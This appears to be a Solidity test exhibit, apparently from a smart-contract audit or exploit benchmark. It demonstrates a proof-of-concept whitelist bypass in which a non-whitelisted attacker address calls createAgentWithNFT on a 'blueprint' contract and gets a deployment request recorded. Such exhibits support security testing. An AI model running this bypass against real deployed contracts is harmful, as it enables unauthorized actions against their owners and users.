// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xB0B);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 0);
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256("arbitrary-project-id");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "https://example.com",
            uint256(0)
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker is whitelisted");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "project not set");

        (, , bytes32[] memory reqs) = blueprint.getProjectInfo(pid);
        assertEq(reqs.length, 1, "deployment not recorded");
    }
}
